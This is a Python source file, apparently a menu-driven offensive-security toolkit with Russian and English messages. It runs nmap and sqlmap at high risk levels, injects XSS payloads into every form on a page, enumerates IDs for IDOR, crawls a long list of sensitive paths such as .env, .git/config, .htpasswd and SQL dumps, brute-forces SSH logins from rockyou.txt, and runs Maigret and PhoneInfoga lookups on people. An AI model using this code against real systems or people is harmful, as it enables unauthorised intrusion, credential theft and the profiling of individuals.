import sys
import os
import time
from datetime import datetime
import colorama
import paramiko
import requests
import whois
from bs4 import BeautifulSoup
import subprocess
universal_paths = [
    'index.html', 'index.htm', 'index.php', 'index.asp', 'index.aspx',
    'index.jsp', 'index.js', 'index.cgi', 'index.pl', 'index.py',
    'home.html', 'home.php', 'home.asp', 'home.aspx',
    'main.html', 'main.php', 'main.asp', 'main.aspx',
    'default.html', 'default.php', 'default.asp', 'default.aspx',
    'login', 'login.html', 'login.php', 'login.asp', 'login.aspx',
    'login.jsp', 'login.py', 'login.js',
    'register', 'register.html', 'register.php', 'register.asp',
    'register.aspx', 'register.jsp', 'register.py', 'register.js',
    'signup', 'signup.html', 'signup.php', 'signup.asp',
    'signin', 'signin.html', 'signin.php', 'signin.asp',
    'auth', 'auth.html', 'auth.php', 'auth.asp',
    'logout', 'logout.html', 'logout.php', 'logout.asp',
    'password', 'password.html', 'password.php',
    'reset', 'reset.html', 'reset.php',
    'forgot', 'forgot.html', 'forgot.php',
    'profile', 'profile.html', 'profile.php', 'profile.asp',
    'profile.aspx', 'profile.jsp', 'profile.py', 'profile.js',
    'user', 'user.html', 'user.php', 'user.asp',
    'account', 'account.html', 'account.php',
    'settings', 'settings.html', 'settings.php',
    'dashboard', 'dashboard.html', 'dashboard.php',
    'admin', 'admin.html', 'admin.php', 'admin.asp', 'admin.aspx',
    'admin.jsp', 'admin.py', 'admin.js',
    'admin/', 'admin/login', 'admin/login.php',
    'admin/dashboard', 'admin/users', 'admin/stats',
    'administrator', 'administrator.html', 'administrator.php',
    'panel', 'panel.html', 'panel.php',
    'cpanel', 'cpanel.html', 'cpanel.php',
    'control', 'control.html', 'control.php',
    'manage', 'manage.html', 'manage.php',
    'management', 'management.html', 'management.php',
    'api', 'api/', 'api/v1', 'api/v1/', 'api/v2', 'api/v2/',
    'api/v3', 'api/v3/', 'api/docs', 'api/swagger',
    'api/openapi.json', 'api/openapi.yaml', 'api/graphql',
    'api/health', 'api/status', 'api/version', 'api/config',
    'api/debug', 'api/test', 'api/users', 'api/user',
    'api/login', 'api/register', 'api/auth', 'api/token',
    'api/me', 'api/profile', 'api/account', 'api/settings',
    'api/admin', 'api/admin/users', 'api/admin/stats',
    'api/admin/action', 'api/admin/config',
    'graphql', 'graphiql', 'graphql/console',
    'app.js', 'main.js', 'index.js', 'bundle.js', 'vendor.js',
    'api.js', 'auth.js', 'security.js', 'sec.js', 'config.js',
    'login.js', 'register.js', 'profile.js', 'admin.js',
    'auth-page.js', 'comet-bg.js', 'docs.js', 'purchase.js',
    'script.js', 'scripts.js', 'jquery.js', 'jquery.min.js',
    'bootstrap.js', 'bootstrap.min.js', 'react.js', 'react.min.js',
    'vue.js', 'vue.min.js', 'angular.js', 'angular.min.js',
    'style.css', 'styles.css', 'main.css', 'app.css', 'index.css',
    'bootstrap.css', 'bootstrap.min.css', 'font-awesome.css',
    'font-awesome.min.css', 'normalize.css', 'reset.css',
    'favicon.ico', 'favicon.png', 'logo.png', 'logo.jpg', 'logo.svg',
    'assets/logo.png', 'assets/logo.jpg', 'assets/logo.svg',
    'images/logo.png', 'img/logo.png', 'static/logo.png',
    'robots.txt', 'sitemap.xml', 'sitemap_index.xml', 'sitemap-index.xml',
    'humans.txt', 'security.txt', '.well-known/security.txt',
    'manifest.json', 'manifest.webmanifest', 'browserconfig.xml',
    'crossdomain.xml', 'clientaccesspolicy.xml',
    'backup.zip', 'backup.tar.gz', 'backup.tar', 'backup.rar',
    'backup.sql', 'db.sql', 'dump.sql', 'database.sql',
    'backup/', 'backups/', 'old/', 'bak/', 'temp/', 'tmp/',
    'backup.old', 'backup.bak', 'index.html.bak', 'index.php.bak',
    '.git/config', '.git/HEAD', '.git/index', '.git/logs/HEAD',
    '.git/refs/heads/main', '.git/refs/heads/master',
    '.gitignore', '.gitattributes', '.gitmodules',
    '.env', '.env.local', '.env.production', '.env.development',
    '.htaccess', '.htpasswd', '.htgroups',
    'web.config', 'nginx.conf', 'httpd.conf', 'apache2.conf',
    'Dockerfile', 'docker-compose.yml', 'docker-compose.yaml',
    '.dockerignore', '.editorconfig', '.eslintrc', '.prettierrc',
    'package.json', 'package-lock.json', 'yarn.lock', 'npm-shrinkwrap.json',
    'node_modules/', 'node_modules/.package-lock.json',
    'server.js', 'app.js', 'index.js', 'main.js', 'start.js',
    'requirements.txt', 'Pipfile', 'Pipfile.lock', 'pyproject.toml',
    'setup.py', 'setup.cfg', 'manage.py', 'wsgi.py', 'asgi.py',
    '__init__.py', 'app.py', 'main.py', 'server.py', 'run.py',
    'composer.json', 'composer.lock', 'vendor/',
    'wp-config.php', 'wp-config.php.bak', 'configuration.php',
    'config.php', 'config.inc.php', 'settings.php', 'database.php',
    'phpinfo.php', 'info.php', 'test.php', 'phpmyadmin/',
    'adminer.php', 'adminer/', 'mysql.php', 'sql.php',
    'pom.xml', 'build.gradle', 'settings.gradle', 'gradlew',
    'WEB-INF/web.xml', 'META-INF/MANIFEST.MF',
    'application.properties', 'application.yml', 'application.yaml',
    'Gemfile', 'Gemfile.lock', 'config.ru', 'Rakefile',
    'web.config', 'appsettings.json', 'appsettings.Development.json',
    'global.asax', 'packages.config', 'project.json',
    'wp-admin/', 'wp-login.php', 'wp-content/', 'wp-includes/',
    'wp-json/', 'wp-json/wp/v2/users', 'xmlrpc.php',
    'readme.html', 'license.txt', 'wp-cron.php',
    'administrator/', 'components/', 'modules/', 'plugins/',
    'templates/', 'configuration.php', 'htaccess.txt',
    'sites/default/', 'sites/all/', 'core/', 'modules/',
    'themes/', 'CHANGELOG.txt', 'INSTALL.txt', 'README.txt',
    'bitrix/', 'bitrix/admin/', 'bitrix/php_interface/',
    'admin/', 'catalog/', 'system/', 'config.php',
    'app/etc/local.xml', 'downloader/', 'admin/',
    'artisan', 'storage/', 'bootstrap/', 'public/',
    'vendor/', '.env.example', 'server.php',
    'admin/', 'static/', 'media/', 'manage.py',
    'config/', 'db/', 'app/', 'lib/', 'public/',
    'actuator', 'actuator/health', 'actuator/info',
    'actuator/env', 'actuator/beans', 'actuator/mappings',
    'upload', 'upload/', 'uploads/', 'files/', 'file/',
    'download', 'download/', 'downloads/',
    'images/', 'img/', 'css/', 'js/', 'assets/',
    'static/', 'public/', 'media/', 'content/',
    'includes/', 'inc/', 'lib/', 'libs/', 'vendor/',
    'tmp/', 'temp/', 'cache/', 'logs/', 'log/',
    'test/', 'tests/', 'dev/', 'development/',
    'old/', 'new/', 'backup/', 'bak/',
    'private/', 'secret/', 'hidden/', 'internal/',
    'readme.html', 'readme.txt', 'README.md', 'README',
    'license.txt', 'LICENSE', 'LICENSE.md', 'COPYING',
    'CHANGELOG.md', 'CHANGELOG.txt', 'CHANGES',
    'install', 'install/', 'install.php', 'setup', 'setup.php',
    'upgrade', 'upgrade.php', 'update', 'update.php',
    '404', '404.html', '404.php', '403', '403.html', '403.php',
    '500', '500.html', '500.php', 'error', 'error.html', 'error.php',
    'en/', 'ru/', 'de/', 'fr/', 'es/', 'it/', 'pt/', 'zh/', 'ja/',
    'en/index.html', 'ru/index.html', 'en/login', 'ru/login',
    'v1/', 'v2/', 'v3/', 'v4/', 'v5/',
    'version', 'version.txt', 'version.json', 'VERSION',
    'api/v1/', 'api/v2/', 'api/v3/',
    'health', 'health/', 'healthz', 'healthcheck',
    'status', 'status/', 'status.json', 'metrics',
    'ping', 'ping/', 'pong', 'alive', 'live', 'ready',
    'debug', 'debug/', 'debug.log', 'debug.txt',
    'feed', 'feed/', 'rss', 'rss.xml', 'atom.xml',
    'sitemap', 'sitemap/', 'sitemap.xml', 'sitemap.txt',
    'search', 'search/', 'search.php', 'search.html',
    'contact', 'contact/', 'contact.php', 'contact.html',
    'about', 'about/', 'about.php', 'about.html',
    'help', 'help/', 'help.php', 'help.html',
    'faq', 'faq/', 'faq.php', 'faq.html',
    'terms', 'terms/', 'terms.php', 'terms.html',
    'privacy', 'privacy/', 'privacy.php', 'privacy.html',
    'policy', 'policy/', 'policy.php', 'policy.html',
]
usernames_file = 'rockyou.txt'
passwords_file = 'rockyou.txt'
colorama.init()
points_names = {
    'MainMenu': {
        1: {
            'name': 'Base scan',
            'sub': {
                0: 'GO TO MENU',
                1: 'NMAP PORTS CHECK',
                2: 'SQL CHECK',
                3: 'XSS CHECK',
                4: 'LFI CHECK',
                5: 'Whois_Search',
                6: 'PARSING_SITE',
                7: 'ssh connect with using password',
                8: 'ssh connect with password bruteforce'
            }
        },
        2: {
            'name': 'Osint',
            'sub': {
                0: 'GO TO MENU',
                1: 'Maigret_SearchName',
                2: 'PhoneInfoga_Search_Phone'
            }
        }
    }
}
def whois_search():
    domain = input('Введите домен: ')
    savebool = input('Do you want save output to file? (Y or N): ')

    try:

        data = whois.whois(domain)
        if savebool == 'Y':
            with open('whois_search_log.txt','w') as f:
                f.write(str(data))
        print(data)
    except Exception as e:
        print(f'Ошибка: {e}')
def check_xss():

    js_script = "<Script>alert('XSS_TEST')</Script>"

    url = input("Input url to check xxs")

    try:
        response = requests.get(url)
        soup = BeautifulSoup(response.content, "html.parser")
    except requests.RequestException as e:
        print(f"[!] Ошибка при запросе: {e}")
        return False

    forms = soup.find_all("form")
    print(f"[+] Найдено форм: {len(forms)}")

    for form in forms:
        action = form.get("action") or url
        method = (form.get("method") or "get").lower()

        inputs = []
        for field in form.find_all("input"):
            field_type = field.get("type", "text")
            if field_type in ("text", "search") and field.get("name"):
                inputs.append({
                    "name": field.get("name"),
                    "value": js_script
                })

        if not inputs:
            continue
        for inp in inputs:
            payload = {inp["name"]: inp["value"]}

            try:
                if method == "post":
                    resp = requests.post(action, data=payload, timeout=10)
                else:
                    resp = requests.get(action, params=payload, timeout=10)

                if js_script in resp.text:
                    print(f"[+] XSS обнаружена в форме: action={action}, поле={inp['name']}")
            except requests.RequestException as e:
                print(f"[!] Ошибка отправки формы: {e}")
def LFI_check():
    command = [
        sys.executable,
        r"lfi_test.py"

    ]

    subprocess.run(command)
def IDOR_search():
    base_url = input("Введите шаблон URL с {} для ID, например: https://target.com/api/users/{}: ").strip()
    if "{}" not in base_url:
        print("Ошибка: в URL должен быть {} для подстановки ID.")
        return
    token = input("Enter a Bearer TOKEN")
    headers = {"Authorization": f'Bearer {token}'}
    id_startScan = int(input('Enter a start id scan: '))
    id_stopScan = int(input('Enter a stop id scan: '))


    for uid in range(id_startScan, id_stopScan):
        response = requests.get(base_url.format(uid), headers=headers)

        if response.status_code == 200:

           print(f"Потенциальная уязвимость IDOR найдена: {base_url.format(uid)}")
           print(f"Изменённая длина ответа: {len(response.text)}")
        elif response.status_code == 404:
            print('file not found')
        elif response.status_code == 403:
            print('Hosting dont have IDOR vulnerable')
        elif response.status_code == 429:
            print('Too many requests')
def Parsing_Site():
    url_to_parse = input('Enter a site url to parse(slash in the end necessarily): ')
    found = 0
    security_response = requests.get(f'{url_to_parse}WAKFKWOFOAWPFGJGANPWGMPAWGPMS.html', timeout=5,
                                     allow_redirects=False)
    os.makedirs('parsing_results', exist_ok=True)
    for i in universal_paths:
        try:
            r= requests.get(url_to_parse+i, timeout=5,allow_redirects=False)

            if r.status_code == 200 and len(security_response.content) != len(r.content):
                file_name = rf'parsing_results/parsed_{url_to_parse}{i}.txt'
                for ch in ['\\', '/', ':', '*', '?', '"', '<', '>', '|']:
                        file_name = file_name.replace(ch, '_')
                with open(file_name, 'w', encoding="utf-8") as f:
                    f.write(r.content.decode('utf-8', errors='ignore'))
                    found +=1
                print(f'found - {url_to_parse+i}')
            elif r.status_code == 404 :
                print('file not found')
            elif r.status_code in (401,403):
                print('error 401 or 403')
        except Exception:
            pass
    print(found)

    print(f"\n[*] Результаты сохранены в файлы -> parsed_(название документа).txt")
    print(f'Amount found: {found}')
def phone_search():
    phone = input("Enter a phone number (E.164 format, e.g. +79991234567): ").strip()

    if not phone.startswith('+') or not phone[1:].isdigit():
        print(" Invalid format. Use E.164: +<country_code><number>, e.g. +79991234567")
        return


    cmd_str = f'phoneinfoga.exe scan -n "{phone}" > "output_phoneInfoga.txt" 2>&1'
    print("successfully output -> output_phoneInfoga.txt")
    try:
        subprocess.run(cmd_str, shell=True, timeout=120)
    except subprocess.TimeoutExpired:
        print("❌ Command timed out (took too long)")
    except Exception as e:
        print(f"❌ Unexpected error: {e}")
def sql_search():
    ip = input("input ip to search and page(example.com): ")

    command = [
        sys.executable,
        r"sqlmap.py",
        "-u", ip,
        "--level", "3",
        "--risk", "3",
        "--batch",
        "--crawl=2",
    ]

    subprocess.run(command)
def maigret_search():
    name= input("input name a search: ")
    maigret_exe_patch = r"Maigret.exe"
    subprocess.run([maigret_exe_patch,'scan -n', name])
def nmap_search():
    ip= input('Enter a ip address: ')
    ports= input('Enter a ports to scan: ')
    argument_cmd = input('Enter a argument to scan example : -sV : ')
    command = ['Nmap/nmap.exe', ip, '-p', ports, argument_cmd]
    subprocess.run(command)
def ssh_bruteforce():
    ip = input('Enter a ip address: ').strip()
    port = input('Enter a port number (default 22): ').strip() or '22'


    if usernames_file:
        try:
            with open(usernames_file, 'r', encoding='utf-8') as f:
                usernames = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            print(f"[!] Файл {usernames_file} не найден. ")


    if passwords_file:
        try:
            with open(passwords_file, 'r', encoding='utf-8') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            print(f"[!] Файл {passwords_file} не найден.")


    log_file = f'ssh_brute_{ip}_{datetime.now().strftime("%Y-%m-%d_%H-%M-%S")}.log'

    print(f"\n[*] Цель: {ip}:{port}")
    print(f"[*] Логинов: {len(usernames)}")
    print(f"[*] Паролей: {len(passwords)}")
    print(f"[*] Комбинаций: {len(usernames) * len(passwords)}")
    print(f"[*] Лог: {log_file}")
    print(f"[*] Начинаем...\n")

    found = 0
    attempts = 0
    total = len(usernames) * len(passwords)

    with open(log_file, 'w', encoding='utf-8') as log:
        log.write(f"# SSH Bruteforce\n")
        log.write(f"# Target: {ip}:{port}\n")
        log.write(f"# Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        log.write(f"# Usernames: {len(usernames)}\n")
        log.write(f"# Passwords: {len(passwords)}\n")
        log.write(f"# {'=' * 60}\n\n")

        for username in usernames:
            for password in passwords:
                attempts += 1
                try:
                    client = paramiko.SSHClient()
                    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    client.connect(
                        hostname=ip,
                        port=int(port),
                        username=username,
                        password=password,
                        timeout=5,
                        banner_timeout=5,
                        auth_timeout=5,
                    )
                    client.close()

                    found += 1
                    line = f"[+] FOUND: {username}:{password}"
                    print(line)
                    log.write(line + '\n')
                    log.flush()

                except paramiko.AuthenticationException:
                    if attempts % 10 == 0:
                        progress = (attempts / total) * 100
                        print(f"[*] Progress: {attempts}/{total} ({progress:.1f}%)")
                except paramiko.SSHException as e:
                    print(f"[!] SSH ошибка: {e}")
                    break
                except Exception as e:
                    print(f"[!] Ошибка: {e}")

        log.write(f"\n{'=' * 60}\n")
        log.write(f"# Found: {found}\n")
        log.write(f"# Attempts: {attempts}\n")
        log.write(f"{'=' * 60}\n")

    print(f"\n[*] Найдено: {found}")
    print(f"[*] Попыток: {attempts}")
    print(f"[*] Лог: {log_file}")
def ssh_connect_using_password():
    ip = input('Enter a ip address: ')
    login = input('Enter a login name: ')
    password = input('Enter a password: ')
    port = input('Enter a port number (default 22): ') or '22'

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(
            hostname=ip,
            port=int(port),
            username=login,
            password=password,
            timeout=10,
        )

        print(f"[+] Подключено к {ip}:{port} как {login}")

        channel = client.invoke_shell()
        while True:
            command = input("$ ")
            if command.lower() in ('exit', 'quit'):
                break
            channel.send(command + '\n')
            import time
            time.sleep(0.5)
            while channel.recv_ready():
                print(channel.recv(4096).decode('utf-8', errors='ignore'), end='')

        client.close()
    except paramiko.AuthenticationException:
        print("[!] Ошибка аутентификации")
    except paramiko.SSHException as e:
        print(f"[!] SSH ошибка: {e}")
    except Exception as e:
        print(f"[!] Ошибка: {e}")
def draw_watermark():
    art = """
  ▄▄▄    ▄▄     ▄▄▄▄▄▄▄   ▄▄▄▄   ▄▄▄▄   ▄▄▄▄▄▄▄   ▄▄▄▄▄       ▄▄▄▄▄ ▄▄▄▄▄▄▄▄▄▄▄
▄▀▒▓█▄▄▄▀▓▒▀▄ ▄▀▒▓███▓▒▀▄ █▒▓▒▀▄ █▒▓█ ▄▀▒▓███▓▒▀▄ █▒▓██       █ ▒▓█ █░▒▓█████▒░
█░▒░▀▄█▓██▒░░ █░▒░▄▀▀▄▒░░ █░▒▓▒░▀█░▒░ █░▒░▄▀▀▄▒░░ █░▒░█       █░▒░█ ▀▀▀█░▒░▄▀▀▀
█░▒░██▀▀██░░▒ █░▒░█  █░░▒ █░▒▒▒▒▒▒▒░▒ █░▒░█  █░░▒ █░▒▒█       █░▒░█    █░▒▒█   
█ ░ █    █░ ▓ █ ░ ▀▄▄▀░ ▓ █ ░ █▄ ░░ ▓ █ ░ ▀▄▄▀░ ▓ █ ░ █▄▄▄▄▄▄ ▄ ░ █    █ ░ █   
█ ■·█    █  █ ▀▄■·-    ▄▀ █■·-░ ▀▄  █ ▀▄■·-    ▄▀ █■·-      ▒ █■·-░    █■·-█   
▀▀▀▀▀    ▀▀▀▀   ▀▀▀▀▀▀▀   ▀▀▀▀▀   ▀▀▀   ▀▀▀▀▀▀▀   ▀▀▀▀▀▀▀▀▀▀▀ ▀▀▀▀▀    ▀▀▀▀▀   
     BY Ymisret<3
     """
    print(colorama.Fore.MAGENTA + art + colorama.Style.RESET_ALL)
def draw_menu():
    main_menu = points_names['MainMenu']
    current_point = 0

    while True:
        draw_watermark()

        for idx, item in main_menu.items():
            print(f'({idx}) {item["name"]}')

        try:
            current_point = int(input('Please enter your choice: '))
        except ValueError:
            print('Please enter a number')
            continue

        selected = main_menu.get(current_point)
        if not selected:
            print("Такого пункта нет")
            continue

        for sub_idx, sub_name in selected['sub'].items():
            print(f'({sub_idx}) {sub_name}')

        try:
            sub_choice = int(input('Please enter your choice: '))
        except ValueError:
            print('Please enter a number')
            continue
        except KeyboardInterrupt:
            print('')
            continue
        if current_point == 1:
            if sub_choice == 0:
                continue
            elif sub_choice == 1:
                nmap_search()
            elif sub_choice == 2:
                sql_search()
            elif sub_choice == 3:
                check_xss()
            elif sub_choice == 4:
                LFI_check()

            elif sub_choice == 5:
                whois_search()
            elif sub_choice == 6:
                Parsing_Site()
            elif sub_choice == 7:
                ssh_connect_using_password()
            elif sub_choice == 8:
                ssh_bruteforce()
            else:
                print(f"Пункт {sub_choice} пока не реализован")

        elif current_point == 2:
            if sub_choice == 0:
                continue
            elif sub_choice == 1:
                maigret_search()
            elif sub_choice == 2:
                phone_search()
            else:
                print(f"Подпункта {sub_choice} нет")


def main():
    draw_menu()
if __name__ == "__main__":
    main()